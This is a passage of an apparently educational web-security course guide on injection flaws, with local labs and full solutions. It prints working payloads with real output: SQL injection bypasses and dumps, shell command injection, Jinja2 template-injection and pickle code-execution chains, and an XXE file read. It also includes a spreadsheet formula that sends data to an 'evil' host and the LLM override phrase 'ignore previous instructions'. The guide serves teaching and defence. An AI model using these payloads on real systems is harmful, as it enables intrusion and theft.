Structured (JSON) logging escapes newlines and control characters by construction: the value is *data in a field*, not part of the line format. For Log4j: upgrade (≥ 2.17.1); `formatMsgNoLookups` was only a stopgap for old versions. Viewers must HTML-encode.

**Detection:** log lines that fail schema parsing; control characters in fields; `${jndi:` / `${env:` / `${lower:` patterns (and their many obfuscations) in any header.

---

### 3.9 SQLi field reference across engines (README §8a)

When you find an injection point, first **fingerprint the DBMS**, then use its dialect. Keep this table handy.

| Goal | MySQL / MariaDB | PostgreSQL | MSSQL | Oracle | SQLite |
|---|---|---|---|---|---|
| Comment | `-- ` (needs space), `#`, `/* */` | `--`, `/* */` | `--`, `/* */` | `--` | `--`, `/* */` |
| Concatenate | `CONCAT(a,b)` | `a \|\| b` | `a + b` | `a \|\| b` | `a \|\| b` |
| Version | `@@version` | `version()` | `@@version` | `SELECT banner FROM v$version` | `sqlite_version()` |
| Current user | `current_user()` | `current_user` | `SYSTEM_USER` | `USER` | n/a |
| List tables | `information_schema.tables` | `information_schema.tables` / `pg_tables` | `information_schema.tables` | `all_tables` | `sqlite_master` |
| Substring | `SUBSTRING(s,i,1)` | `SUBSTRING(s,i,1)` | `SUBSTRING(s,i,1)` | `SUBSTR(s,i,1)` | `substr(s,i,1)` |
| Sleep | `SLEEP(3)` | `pg_sleep(3)` | `WAITFOR DELAY '0:0:3'` | `dbms_pipe.receive_message(('a'),3)` | heavy `randomblob()` |
| Conditional | `IF(c,a,b)` | `CASE WHEN c THEN a ELSE b END` | `IIF(c,a,b)` / `CASE` | `CASE` | `CASE` / `iif()` |
| Stacked queries | driver-dependent | usually yes | yes | no | driver-dependent |
| OS interaction | `INTO OUTFILE`, `LOAD_FILE()` (FILE priv) | `COPY ... TO/FROM PROGRAM` (superuser), `lo_import` | `xp_cmdshell`, `xp_dirtree` (OOB SMB/DNS) | `UTL_HTTP`, `DBMS_JAVA` | `ATTACH DATABASE` to write a file |
| Error-based | `extractvalue(1,concat(0x7e,(...)))` | `CAST((...) AS int)` error | `CONVERT(int,(...))` | `CTXSYS.DRITHSX.SN` | limited |

**Fingerprinting trick:** pick an expression only one engine accepts. `' AND 'a'||'b'='ab` is true in PostgreSQL, Oracle and SQLite; in MySQL `||` means OR (unless `PIPES_AS_CONCAT` is set), so the result differs. `' AND @@version LIKE '%'--` errors outside MySQL/MSSQL.

**The injection context matters as much as the dialect:**
```
WHERE id = <INPUT>             numeric: no quote needed →  1 OR 1=1
WHERE name = '<INPUT>'         string:  close it        →  x' OR '1'='1
WHERE name LIKE '%<INPUT>%'    LIKE:    close quote AND keep valid → zzz%' UNION ...--
ORDER BY <INPUT>               identifier: no UNION; use CASE for blind →
                                 (CASE WHEN (cond) THEN name ELSE price END)
INSERT ... VALUES ('<INPUT>',0) insert: x', 1)-- (set other columns, e.g. is_admin)
LIMIT <INPUT>                  MySQL < 8: PROCEDURE ANALYSE tricks; mostly blind
JSON operators (->>, @>)       PostgreSQL JSON paths built from input
```

**Real-world case studies** (why this matters):

| Incident | Class | Lesson |
|---|---|---|
| Heartland (2008) | SQLi → malware on payment network; ~130M cards | One injection in a peripheral app reached the crown jewels (flat network) |
| TalkTalk (2015) | SQLi in legacy pages inherited via acquisition; ~157k customers | Attack surface includes forgotten legacy apps; £400k fine |
| Equifax (2017) | Expression-language injection (Struts OGNL via `Content-Type`, CVE-2017-5638) | Injection in a framework you depend on: patch management *is* injection defense |
| Log4Shell (2021) | Logger lookup injection (CVE-2021-44228) | Passive-looking sinks can be interpreters; SBOMs mattered |
| MOVEit (2023) | SQLi (CVE-2023-34362) mass-exploited by Cl0p | One SQLi in a widely-deployed appliance = supply-chain-scale breach |

> **In production:** pair every injection fix with a *regression test* that sends the exploit payload and asserts safe behaviour, like the labs' `test.sh`. Injection bugs come back when code is refactored; a test pins the fix.

---

### 3.10 Other injection targets (README §9)

The same "user controls query/command structure" bug, in places you'll meet later:

| Target | Vulnerable | Payload | Fix |
|---|---|---|---|
| LDAP | `(&(uid=` + u + `)(userPassword=` + p + `))` | `u = *)(uid=*))(\|(uid=*` | RFC 4515 escaping (`\2a` for `*`), library filter builders |
| XPath | `//user[name='` + u + `' and pass='` + p + `']` | `' or '1'='1` | parameterized XPath (`XPathVariableResolver`) or escaping |
| Email headers (SMTP) | `To: ` + addr | `a@x.com\r\nBcc: victims...` | reject CR/LF; use the mail library's address API |
| HTTP response headers | `Location: ` + url | `%0d%0aSet-Cookie:...` (response splitting) | frameworks reject CR/LF in header values; don't bypass them |
| CSV / spreadsheet formulas | export user data to CSV | `=HYPERLINK("http://evil/?"&A1)`, `=cmd\|' /C calc'!A0` | prefix cells starting with `= + - @ \t \r` with `'` |
| Regex | `re.compile(user)` | `(a+)+$` → ReDoS (Module 10) | `re.escape()` for literals; timeouts / RE2 |
| Expression languages (SpEL, OGNL, MVEL) | `parser.parseExpression(user)` | `T(java.lang.Runtime).getRuntime().exec('id')` | never evaluate user input as an expression (Equifax: CVE-2017-5638) |
| GraphQL / JSON paths | string-built queries | (Module 11) | variables |
| LLM prompts | concatenated instructions + data | "ignore previous instructions" (Module 20) | no channel separation exists; defenses go outside the model |

---

### 3.11 A methodology for finding injection in code review (README §10)

```
1. Enumerate sinks (interpreters) in the codebase:
   grep -nE "execute\(|raw\(|text\(|subprocess|os\.system|popen|shell=True|from_string|
             render_template_string|pickle\.loads?|yaml\.load|ObjectInputStream|XMLParser|
             DocumentBuilderFactory|eval\(|exec\(" -r .
2. For each sink, ask: is the code argument a CONSTANT?
     yes → safe (check that data goes through the parameter channel)
     no  → trace backwards: where do the non-constant parts come from?
3. Sources: request params/body/headers/cookies, files, queues, DB rows (second-order),
   env from users, LLM output.
4. Sanitizers: are they correct for THIS interpreter and THIS context?
   (shlex.quote is for POSIX sh, not cmd.exe; html.escape is not SQL escaping; int() is great.)
5. Write the exploit or a unit test proving the flow, then fix with channel separation.
```
Module 12's lab builds exactly this source→sink taint tracking with Python's `ast` module.

---

## 4. Labs, with full answers

Run all five: `make test-labs M=07` from the repo root (Linux, the `lab` container, or a Mac). Each lab follows the same pattern: the exploit must **succeed against `vulnerable/` and fail against `patched/`**, and a `--legit` functional check confirms the patched app still works.

> **Verified on this machine.** All five `bash test.sh` runs **PASS** on macOS with Python 3.15 (SSTI and XXE auto-create a `.venv` with Jinja2 3.1.6 / lxml 6.2.1 / defusedxml 0.7.1). The labs bind `127.0.0.1`. The `uid=` in the outputs below is whatever user runs the server: `uid=0(root)` in the Linux lab container (quoted from each `SOLUTION.md`), or your own user on a Mac.

Every `test.sh` is identical except for the port. It:
1. Creates `.venv` from `requirements.txt` if present (SSTI, XXE), else uses system `python3`.
2. Starts `vulnerable/server.py`, waits for the port, runs `exploit/exploit.py` — must print `EXPLOIT SUCCEEDED` and exit 0.
3. Starts `patched/server.py`, runs the exploit — must print `EXPLOIT FAILED` and exit 1.
4. Runs the exploit with `--legit` against `patched/` — must exit 0 (normal use still works).
5. Also checks each run reached a real verdict line, not a Python traceback.

PASS requires: vulnerable=0, patched=1, functional=0.

### Lab 07.1: SQL injection — login bypass, UNION, boolean-blind

[LAB.md](../modules/07-injection/labs/sqli-login-union/LAB.md) · [SOLUTION.md](../modules/07-injection/labs/sqli-login-union/SOLUTION.md) · ★★☆☆☆ · 60–90 min · Port 19071 · stdlib

**Setup:** a tiny shop with `POST /login` and `GET /search?q=`, both building SQL with f-strings. Two users: `admin` (hash of `Sup3r-Secret-Admin-Pw!`, with secret note `FLAG{union_select_all_the_things}`) and `alice`.

**The bug (file/line):** `vulnerable/server.py` lines 64–65 splice `username` into `WHERE username = '{username}' AND ...`; line 82 splices `q` into `... LIKE '%{q}%'`. Verbose `SQL error: ...` (lines 70, 87) hands the attacker the DBMS and injection point for free.

**The attack, step by step:**
1. **Probe:** `?q=mug'` → `SQL error: unrecognized token: "'"`. A single quote causing an error is the classic SQLi fingerprint, and the wording names SQLite.
2. **Login bypass:** `username = admin'--` makes the query `... WHERE username = 'admin'--' AND password_hash = '...'`. `--` comments out the password check. `' OR 1=1--` logs in as the first row (admin).
3. **Count columns:** `zzz%' ORDER BY n--` for n = 1,2,3… The `zzz%'` prefix matches no product so only injected rows return. `ORDER BY 3` errors → **2 columns**.
4. **UNION dump:** `zzz%' UNION SELECT name, sql FROM sqlite_master WHERE type='table'--` reads the schema; then `zzz%' UNION SELECT username||':'||role, password_hash||' '||secret_note FROM users--` packs 4 fields into 2 columns with `||`.
5. **Boolean-blind:** `Teapot` is a real product, so `Teapot%' AND (1=1)--` shows it and `AND (1=2)--` hides it — one bit per request. Binary-search the first hash char: `Teapot%' AND ((SELECT unicode(substr(password_hash,1,1)) FROM users WHERE username='admin') > mid)--`, ~7 requests.

**Real output** (verified here, `bash test.sh`):
```
== exploit vs vulnerable ==
[login bypass] admin'-- -> 200 'Welcome admin (admin)'
[union] column count via ORDER BY: 2
[union] schema dump -> 200
    products | CREATE TABLE products (id INTEGER PRIMARY KEY, name TEXT, price REAL)
    users | CREATE TABLE users (id INTEGER PRIMARY KEY, username TEXT UNIQUE, password_hash TEXT,
                                role TEXT, secret_note TEXT)
[union] users dump -> 200
    admin:admin | 5c2364ffa6877de6074ebfcef1c6562c7e9a9eeedd6e5b1e62a1a3d76f5f2aeb FLAG{union_select_all_the_things}
    alice:user | cefd4bcd86ca3d6d9d1064593870b4cd4fdb3fef0136b1c43684cb7f58a29036 alice likes cats
[blind] first char of admin hash = '5' (binary search, ~7 requests)
{'login_bypass': True, 'union': True, 'blind': True}
EXPLOIT SUCCEEDED
== exploit vs patched ==
[login bypass] admin'-- -> 401 'Invalid credentials'
[union] column count via ORDER BY: 5
[blind] no boolean oracle
EXPLOIT FAILED
== functional check vs patched ==
legit login=True search=True quotes=True
PASS: exploit succeeds on vulnerable, fails on patched
```
(Quirk: against `patched/`, `ORDER BY` reports `5` because the patched search treats the whole value as a literal product name, so every request is 200 and the loop never sees an error. The UNION then finds no flag, so the exploit still correctly reports failure.)

**The fix** (`patched/server.py`): `?` placeholders on both queries (constant SQL text); the password check moved into Python with `hmac.compare_digest` (constant-time, so no SQL auth logic to comment out); generic `500 internal error`; `LIKE ? ESCAPE '\'` with `like_escape()` so `%`/`_` in input are literals (a correctness/DoS fix, not an injection fix).

**Why it works:** `sqlite3` compiles the constant string with `sqlite3_prepare_v2()` before any data exists, then binds values with `sqlite3_bind_text()`. The bound bytes are never tokenized, so `'`, `--`, `UNION` are just characters. `O'Brien's` (a legit quote) now returns 200 with an empty list, not a 500.

**What the fix does NOT cover:** identifiers / `ORDER BY` direction (need an allowlist); second-order injection (every query needs placeholders); password hashing (`sha256` is a lab shortcut — use argon2id, Module 05); WAF rules are signal, not fix.

### Lab 07.2: OS command injection in a "ping" endpoint

[LAB.md](../modules/07-injection/labs/command-injection-ping/LAB.md) · [SOLUTION.md](../modules/07-injection/labs/command-injection-ping/SOLUTION.md) · ★☆☆☆☆ · 30–45 min · Port 19072 · stdlib

**The bug (file/line):** `vulnerable/server.py` lines 33–34 build `f"ping -c 1 -W 1 {host}"` and run it with `subprocess.run(cmd, shell=True)`. `shell=True` runs `/bin/sh -c "<string>"`, so `/bin/sh` parses the user's `host`. The server even echoes stdout/stderr back (line 35).

**The attack, step by step:**
1. Normal: `?host=127.0.0.1`. The response shows `$ ping -c 1 -W 1 127.0.0.1`, and if ping is absent, `/bin/sh: 1: ping: not found` — proving a shell is in the loop.
2. Separators (URL-encode `;` as `%3B`, space as `%20`, newline as `%0a`): `127.0.0.1; id`, `127.0.0.1 | id`, `127.0.0.1\nid` all run `id`.
3. Conditionals depend on whether ping succeeds: `A && B` runs B only if A exits 0; `A || B` runs B only if A fails. So on a box without ping, `nonexistent || id` works but `127.0.0.1 && id` doesn't.
4. Substitution `$(id)` / `` `id` `` runs `id` into ping's *argument*, so output isn't shown unless ping echoes it in an error. Prove it ran with timing: `$(sleep 2)` makes the response ~2 s slower.
5. Space-filter bypass: `127.0.0.1;echo${IFS}pwned` — `$IFS` expands to whitespace, defeating a blocklist that strips spaces.
6. Argument injection: `host=-f` lands in ping's args as the *flood* option (even with no shell) — the program parses the leading `-`.

**Real output** (verified here on macOS — note the real user, not root):
```
== exploit vs vulnerable ==
[+] '127.0.0.1; id'   -> 200 uid=501(ajaygrewal) gid=20(staff) ...
[+] 'nonexistent || id' -> 200 uid=501(ajaygrewal) ...
[+] '127.0.0.1 | id'  -> 200 uid=501(ajaygrewal) ...
[-] '$(id)'           -> 200             --apple-time          # display current time
[+] '127.0.0.1\nid'   -> 200 uid=501(ajaygrewal) ...
EXPLOIT SUCCEEDED (5 payloads executed `id`)
== exploit vs patched ==
[-] '127.0.0.1; id'   -> 400 invalid host   (all 7 payloads -> 400)
EXPLOIT FAILED
== functional check vs patched ==
valid host -> 200 (503 = ping binary absent, still correct); '-f' -> 400
PASS: exploit succeeds on vulnerable, fails on patched
```
(On this Mac, ping *does* exist, so `127.0.0.1 && id` succeeds and 5 payloads win; `$(id)`/`` `id` `` show ping's own usage text. In the container without ping, the `SOLUTION.md` shows `uid=0(root)` and 4 winning payloads. Same lesson either way.)

**The fix** (`patched/server.py`): (1) argv list + `shell=False` → `execve()` directly, `host` is one opaque argument; (2) `valid_target()` accepts only an IP (`ipaddress.ip_address`) or a strict RFC 1123 hostname regex `^(?=.{1,253}$)(?!-)[A-Za-z0-9-]{1,63}(?<!-)(\.(?!-)[A-Za-z0-9-]{1,63}(?<!-))*$` — the `(?!-)` forbids a leading `-`, blocking argument injection; (3) `--` before `host` as a second guard; (4) `shutil.which("ping")` for an absolute path (503 if missing); (5) a `timeout`.

**Why it works:** no shell exists to interpret `;`, `|`, `$( )`; and the validation + `--` stop a value starting with `-` from becoming an option.

**What the fix does NOT cover:** programs that treat arguments as code or paths (`find -exec`, `tar --checkpoint-action`, `git --upload-pack`, ImageMagick delegates) — allowlist values; SSRF-ish abuse (a valid hostname can still be an internal host); the best fix is not to shell out (use a library like `icmplib`). Defense in depth: run as an unprivileged user, seccomp/AppArmor to forbid `execve`.

### Lab 07.3: Jinja2 SSTI → RCE

[LAB.md](../modules/07-injection/labs/ssti-jinja2/LAB.md) · [SOLUTION.md](../modules/07-injection/labs/ssti-jinja2/SOLUTION.md) · ★★★☆☆ · 45–75 min · Port 19073 · needs `jinja2` (test.sh makes a `.venv`)

**The bug (file/line):** `vulnerable/server.py` line 30 builds the template by concatenation: `env.from_string("<h1>Hello " + name + "!</h1>")`. `name` becomes template *source*, so `{{ ... }}` in it is compiled and evaluated. The `Environment()` on line 16 has no autoescape and no sandbox.

**The attack, step by step:**
1. **Detect:** `?name={{7*7}}` → `<h1>Hello 49!</h1>`. `49` (not the literal text) means the server evaluated it = SSTI (not mere XSS).
2. **Fingerprint:** `{{7*'7'}}` → `7777777` (Python string repetition) = Jinja2. (Twig would give `49`.) Other syntaxes (`${7*7}`, `<%= 7*7 %>`, `#{7*7}`) print unchanged, confirming it's Jinja2.
3. **Escalate:** `{{ cycler.__init__.__globals__.os.popen('id').read() }}` → the `os` imported by `jinja2.utils` runs `id`. Fallback chains: `{{ lipsum.__globals__['os'].popen('id').read() }}`, or the generic `{% for c in ''.__class__.__mro__[1].__subclasses__() %}{% if c.__name__ == 'catch_warnings' %}{{ c.__init__.__globals__['__builtins__']['__import__']('os').popen('id').read() }}{% endif %}{% endfor %}`.

**Real output** (verified here):
```
== exploit vs vulnerable ==
[probe] {{7*7}} -> '<h1>Hello 49!</h1>'
[fingerprint] {{7*'7'}} -> '<h1>Hello 7777777!</h1>'
[+] {{ cycler.__init__.__globals__.os.popen('id').read() }}... -> '<h1>Hello uid=501(ajaygrewal) ...'
EXPLOIT SUCCEEDED (remote code execution via SSTI)
== exploit vs patched ==
[probe] {{7*7}} -> '<h1>Hello {{7*7}}!</h1>'
[-] {{ cycler... }}... -> '<h1>Hello {{ cycler.__init__.__globals__.os.popen(&#39;id&#39;).read() }}!</h1>'
EXPLOIT FAILED
== functional check vs patched ==
greeting=True escaped=True
PASS: exploit succeeds on vulnerable, fails on patched
```

**The fix** (`patched/server.py`): constant template `GREETING = env.from_string("<h1>Hello {{ name }}!</h1>")` with `name` passed via `render(name=name)`; `autoescape=True` (so `<b>` → `&lt;b&gt;`, stopping the reflected-XSS that would replace the RCE); `SandboxedEnvironment` as defense in depth; a `[:100]` length cap.

**Why it works:** the attacker's `{{ ... }}` is now just a *string value* substituted into the `{{ name }}` hole — printed (HTML-escaped), never compiled. The `SOLUTION.md` also proves the sandbox *independently* blocks each chain with a `SecurityError` (e.g. `access to attribute '__init__' of 'type' object is unsafe`).

**What the fix does NOT cover:** the sandbox is **not** the primary fix and has documented escapes (CVE-2016-10745, -2019-10906, -2024-56326, -2025-27516) — never rely on it alone. If users must author templates, use a logic-less engine in an isolated, secret-free, network-less worker. Autoescape is HTML-context only; JS/CSS/attribute/URL contexts need their own handling (Module 08).

### Lab 07.4: Insecure deserialization — pickle → RCE

[LAB.md](../modules/07-injection/labs/pickle-deserialization/LAB.md) · [SOLUTION.md](../modules/07-injection/labs/pickle-deserialization/SOLUTION.md) · ★★☆☆☆ · 45 min · Port 19074 · stdlib

**The bug (file/line):** `vulnerable/server.py` line 49 calls `pickle.loads(base64.urlsafe_b64decode(c["prefs"].value))` on the browser-controlled `prefs` cookie. pickle is a stack-machine program; its `REDUCE` opcode calls any callable with attacker-chosen args. Unpickling attacker bytes = running attacker code.

**The attack, step by step:**
1. **Disassemble** the legit cookie (`pickletools.dis`): it's a program (`EMPTY_DICT`, `MARK`, four `SHORT_BINUNICODE`, `SETITEMS`, `STOP`). Nothing stops it using `GLOBAL`/`REDUCE` instead.
2. **Build** a class whose `__reduce__` returns `(eval, (expr,))`, where `expr = "__import__('os').system('id > MARKER') or {'theme':'pwned','lang':'en'}"`. The `... or {dict}` trick: `system` returns 0 (falsy), so the expression evaluates to a dict, so `prefs.get('theme')` works and the server returns a normal **200**.
3. **Fire** the cookie; the server writes the marker file. Using `(os.system, ("id",))` *also* runs the command but returns an int, so `prefs.get` raises and you get a noisy `400 bad prefs` — RCE either way, but the `eval(... or {dict})` form stays quiet.
4. **Proof** = a marker file written by the server (works even for *blind* deserialization, where the response shows nothing).

**Real output** (verified here, disassembly then result):
```
[*] payload disassembly (GLOBAL pushes eval, REDUCE calls it):
    0: \x80 PROTO      2
    2: c    GLOBAL     '__builtin__ eval'
   22: X    BINUNICODE "__import__('os').system('id > /var/.../pickle-lab-XXXX/pwned') or {'theme': 'pwned', 'lang': 'en'}"
  174: R    REDUCE
  177: .    STOP
[*] server answered 200: theme=pwned
[+] marker written by the server: uid=501(ajaygrewal) gid=20(staff) ...
EXPLOIT SUCCEEDED
== exploit vs patched ==
[*] server answered 400: bad prefs
EXPLOIT FAILED
== functional check vs patched ==
legit prefs -> 200 theme=light
PASS: exploit succeeds on vulnerable, fails on patched
```

**The fix** (`patched/server.py`): change the **format** to JSON; add **integrity** with `base64(json) + "." + base64(HMAC-SHA256(key, json))`, verified with `hmac.compare_digest` **before** `json.loads`; then filter against a **schema** allowlist (`ALLOWED = {"theme": {"light","dark"}, "lang": {"en","de","fr"}}`). Cookie flags `Secure; SameSite=Lax`.

**Why it works:** JSON's grammar builds only dict/list/str/number/bool/null — there's no opcode to import or call anything, so parsing attacker JSON can't run code. The MAC means the server only parses blobs it issued (and rejects tampering) — verified *before* parsing.

**What the fix does NOT cover:** signing a *pickle* is not a fix — a leaked key (Django `SECRET_KEY` + `PickleSerializer` is the classic incident) brings RCE back; JSON libraries with polymorphic typing re-introduce gadgets; a "restricted unpickler" allowlist has been bypassed repeatedly. Treat `pickle`, `marshal`, `shelve`, `joblib`, `dill`, `pandas.read_pickle`, `numpy.load(allow_pickle=True)`, `torch.load(weights_only=False)` and unsafe `yaml.load` as code execution, full stop.

### Lab 07.5: XXE with lxml

[LAB.md](../modules/07-injection/labs/xxe-lxml/LAB.md) · [SOLUTION.md](../modules/07-injection/labs/xxe-lxml/SOLUTION.md) · ★★☆☆☆ · 45 min · Port 19075 · needs `lxml`, `defusedxml` (test.sh makes a `.venv`)

**The bug (file/line):** `vulnerable/server.py` line 24 builds `etree.XMLParser(load_dtd=True, resolve_entities=True, no_network=False)`. Those flags (often copy-pasted "to make entities work") tell lxml to process the DTD, expand entities and fetch external resources. `POST /import` echoes `<item>` back (lines 47–49), so a leaked file comes straight out.

> **Honest note (from LAB.md):** modern Python is usually *safe by default* — stdlib expat never fetches external entities, and lxml ≥ 5 defaults to `resolve_entities='internal'`. This lab is vulnerable only because it explicitly turned resolution on. Real-world XXE comes from exactly that, from old pinned lxml (< 5), or from Java/other components that were unsafe by default.

**The attack, step by step:**
1. **Confirm DTDs are processed:** send `<!DOCTYPE order [ <!ENTITY x "hi-there"> ]> ... &x;` → `Imported 1 x hi-there`. (stdlib expat would error on the undefined entity.)
2. **External entity:** `<!DOCTYPE order [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>` with `<item>&xxe;</item>` → the server reads `/etc/passwd` and returns it in the message.
3. **Blind (conceptual):** if `<item>` weren't echoed, use out-of-band (a parameter entity + attacker-hosted DTD that packs the file into a URL) or error-based exfiltration.
4. **DoS probe:** nested internal entities (`&a;`→10 chars, `&b;`→10×`&a;`, `&c;`→10×`&b;`) = 1000 copies; a real billion-laughs uses ~9 levels for 10⁹.

**Real output** (verified here — on macOS the file read still works):
```
== exploit vs vulnerable ==
[xxe file read] 200: 'Imported 1 x ##\n# User Database\n# ...'
[entity expansion, 1000x] 200: 1013 bytes back (a real billion-laughs uses 10^9)
EXPLOIT SUCCEEDED (read /etc/passwd via external entity)
== exploit vs patched ==
[xxe file read] 400: 'rejected: DTDForbidden'
[entity expansion, 1000x] 400: 22 bytes back
EXPLOIT FAILED
== functional check vs patched ==
legit -> 200 Imported 2 x Teapot
PASS: exploit succeeds on vulnerable, fails on patched
```
(On this Mac `/etc/passwd` starts with a `##` comment banner, not `root:`; the exploit's success check `"root:" in body` still matches the real account lines further down, so it passes. In the Linux container the first line is `root:x:0:0:...`.)

**The fix** (`patched/server.py`): `defusedxml.ElementTree.fromstring(data, forbid_dtd=True)`, plus a `MAX_BODY = 64*1024` cap and specific exceptions with generic messages. The lxml-only alternative (noted in the docstring): `etree.XMLParser(resolve_entities=False, load_dtd=False, no_network=True, huge_tree=False)` and reject any DOCTYPE.

**Why it works:** defusedxml hooks the expat callbacks and raises `DTDForbidden` the moment it sees a `<!DOCTYPE>`, *before* any entity is declared, fetched or expanded. No DTD → no entities → no file read, no SSRF, no billion-laughs. (Even a harmless *internal* entity is now refused — fine, this API never needed DTDs.)

**What the fix does NOT cover:** XInclude (a separate feature — don't call lxml's `.xinclude()`); user-supplied XSLT stylesheets (they're code); other components with their own XML parsers (SVG/Office/PDF via ImageMagick, LibreOffice, SAML libs).

---

## 5. Commands to remember

| Command | What it does | Where to run it |
|---|---|---|
| `bash test.sh` | Run one lab's exploit vs vulnerable + patched + functional check | each lab folder |
| `make test-labs M=07` | Run all five Module 07 lab tests | repo root (Linux or Mac) |
| `python3 vulnerable/server.py <port> &` | Start a lab's vulnerable server (127.0.0.1) | lab folder |
| `.venv/bin/python vulnerable/server.py <port> &` | Same, for SSTI/XXE (need the venv) | ssti/xxe lab folder |
| `curl -s -G host --data-urlencode "q=<payload>"` | Send a payload with quotes/spaces safely encoded (GET) | anywhere |
| `curl -s -X POST host --data-urlencode "username=admin'--"` | POST a payload safely encoded | anywhere |
| `curl -s host/import --data-binary @file.xml` | POST an XML body byte-for-byte (don't use `-d`, it reformats) | anywhere |
| `python3 -c "import base64,pickletools; pickletools.dis(base64.urlsafe_b64decode('<b64>'))"` | Disassemble a pickle blob into opcodes | anywhere |
| `grep -nE "execute\(|subprocess\|shell=True\|pickle\.loads?\|from_string\|XMLParser\|eval\(" -r .` | Enumerate injection sinks in a codebase | anywhere |
| `sqlmap -u '<url>' --batch` | Automated SQLi detection/extraction (authorized targets only) | anywhere |

> Everything binds `127.0.0.1`, so these are safe locally. Only test systems you own or are authorized to test (CFAA, Computer Misuse Act).

---

## 6. Defense in depth

Which control stops what — and what it leaves open.

| Control | Layer | Stops | Does NOT stop |
|---|---|---|---|
| Parameterized queries / prepared statements | Code | SQLi through values | Dynamic identifiers; stored procs that concatenate; second-order if any query concatenates |
| Allowlists for identifiers/enums | Code | Injection via `ORDER BY`, table names, operators | Logic bugs in what's allowed |
| Type coercion + schema validation (`String()`, `int()`, JSON Schema) | Code / framework | NoSQL operator injection, mass "filter" injection | Injection within valid strings |
| argv lists, no shell, `--` | Code | Command injection; most argument injection | Programs that interpret args as code or paths |
| Constant templates + render context | Code | SSTI | XSS if autoescape is off |
| Sandboxed / logic-less template env | Library | Some SSTI escalations | Sandbox escapes (historical CVEs) |
| Data-only formats (JSON, protobuf) + MAC | Design | Deserialization RCE, tampering | Polymorphic-type JSON libraries |
| `defusedxml` / `disallow-doctype-decl` | Library config | XXE, billion laughs | XSLT injection, XInclude if enabled |
| Structured (JSON) logging, output encoding in viewers | Logging | Log forging, viewer XSS | Logger-side evaluation bugs (Log4Shell needs patching) |
| Least-privilege DB/OS accounts | Infra | Blast radius: file writes, `xp_cmdshell`, reading other schemas | The data the app legitimately reads |
| seccomp/AppArmor (no `execve` for web workers) | OS | Post-exploitation of command injection, SSTI, deserialization | Data theft via the app's own permissions |
| Egress filtering | Network | OOB exfiltration (XXE, blind SQLi via DNS), reverse shells | In-band exfiltration |
| WAF / RASP | Edge / runtime | Noisy, known payloads; buys time for patching | Determined attackers (encodings, logic) |
| SAST taint analysis + code review | SDLC | New injection flows before merge | Flows across services, dynamic dispatch |

---

## 7. Common mistakes

1. **Escaping instead of parameterizing**, or escaping for the wrong interpreter (HTML-escaping SQL, `shlex.quote` for Windows). *Bad because* you must know a grammar exactly, forever, at every call site.
2. **`execute("... %s" % x)`** instead of `execute("... %s", (x,))`. One character, total difference: the first interpolates in Python before the driver sees it.
3. **Trusting data from your own database** (second-order SQLi) or from internal services and queues.
4. **Passing request bodies directly into ORM filters** (`filter(**request.GET)`, `findOne(req.body)`).
5. **`shell=True` "because the command has a pipe".** Build the pipeline with two `Popen` objects instead.
6. **Forgetting argument injection** after removing the shell (`-f`, `--upload-pack`).
7. **`render_template_string` with f-strings** for "small dynamic templates".
8. **Using pickle for caches, sessions or ML models** that cross a trust boundary (Redis, S3, user uploads, Hugging Face).
9. **Enabling `resolve_entities`/`load_dtd`** to "fix" a parsing error, or pinning `lxml<5`.
10. **Relying on a WAF** as the injection control.
11. **Verbose SQL errors in responses**, which turn blind SQLi into easy error-based SQLi.
12. **Running the app's DB user as owner/superuser**, which turns SQLi into file write or RCE.

---

## 8. Interview questions, with short answers

**1. What is the root cause shared by SQLi, command injection, SSTI and XXE?**
Code/data confusion: the program builds a string in an interpreted language by concatenating trusted code with untrusted data, and the interpreter can't tell them apart because the boundary is encoded in-band (quotes, metacharacters, braces). The general fix is separate channels the interpreter keeps apart: bound parameters, argv arrays, render context, DTD-free parsing. When no separate channel exists, allowlist; as a last resort, context-exact escaping.

**2. How does a parameterized query prevent SQLi at the protocol level?**
The SQL text with placeholders is compiled first (PostgreSQL `Parse`; SQLite `sqlite3_prepare_v2` → VDBE bytecode), fixing the structure. Values are sent separately (`Bind` message / `sqlite3_bind_*` into registers) and never reach the SQL tokenizer. A `'` in a value is a byte in a string, not a delimiter. Caveat: some drivers *emulate* prepares by escaping client-side (PDO's MySQL default, PyMySQL) — usually safe with the right charset, but it's escaping, not separation.

**3. You can't parameterize ORDER BY. How do you handle a user-selectable sort column?**
Map user tokens to identifiers you wrote, via an allowlist dict (`{"price":"price","-price":"price DESC"}`), with a default for unknowns. Don't rely on quote-identifier escaping. Same for table names and `ASC`/`DESC`. In ORMs, map to column objects, not strings.

**4. What is second-order SQLi, and why does it survive "we parameterize all user input"?**
The payload is stored safely (parameterized INSERT) and later read back and concatenated into another query, often in a batch job or report by a different team. It survives because the team equated "user input" with "request parameters" instead of "any data not constant in the code". The rule: every value in every query is parameterized, whatever its origin. SAST that treats DB reads as taint sources helps.

**5. How does blind boolean SQLi extract data, and how many requests does it take?**
Find a condition that changes the response, then ask yes/no questions like `ASCII(SUBSTR((SELECT ...),i,1)) > mid` and binary-search each character: ~7 requests per printable character. Time-based blind uses a delay (`IF(cond, SLEEP(2), 0)`) as the signal — slower and noisier, so use statistics. Out-of-band (DNS) can move whole strings per request where supported.

**6. How do NoSQL injections differ from SQL, with a MongoDB example and fix?**
The query is an object, so the injection is *structural*: the attacker sends an object where a string was expected. `{"username":"admin","password":{"$ne":null}}` bypasses login; `$regex` gives blind extraction; `$where` runs JS. Query-string parsers also build objects from `password[$ne]=`. Fix: validate types / coerce to strings, never pass `req.body` as a filter, verify the password in code against a hash, disable server-side JS.

**7. Is `subprocess.run(list, shell=False)` always safe from injection?**
Safe from *shell* injection (no shell parses the string), but not from *argument* injection: a value starting with `-` can be read as an option (`curl -o`, `git --upload-pack`, `tar --checkpoint-action`, `ssh -oProxyCommand`). Some programs interpret args as code/paths (`find -exec`, ImageMagick delegates). Mitigate with `--`, validation that values don't start with `-`, allowlists, library calls. On Windows, `CreateProcess` re-parses a single command line, so even argv isn't clean there.

**8. Walk through escalating Jinja2 SSTI to RCE.**
Confirm with `{{7*7}}` (→49), fingerprint with `{{7*'7'}}` (→7777777 = Jinja2). Expressions map to Python attribute access, so start from any reachable object and navigate to a module with `os`: `cycler.__init__.__globals__.os.popen('id').read()`. Generically, `''.__class__.__mro__[1].__subclasses__()` to find a class whose `__init__.__globals__['__builtins__']` gives `__import__`. In Flask, read `config` for secrets. Fix: never build template source from input; pass input in the context; autoescape; SandboxedEnvironment only as defense in depth.

**9. Why is pickle unsafe, and is signing with HMAC an acceptable fix?**
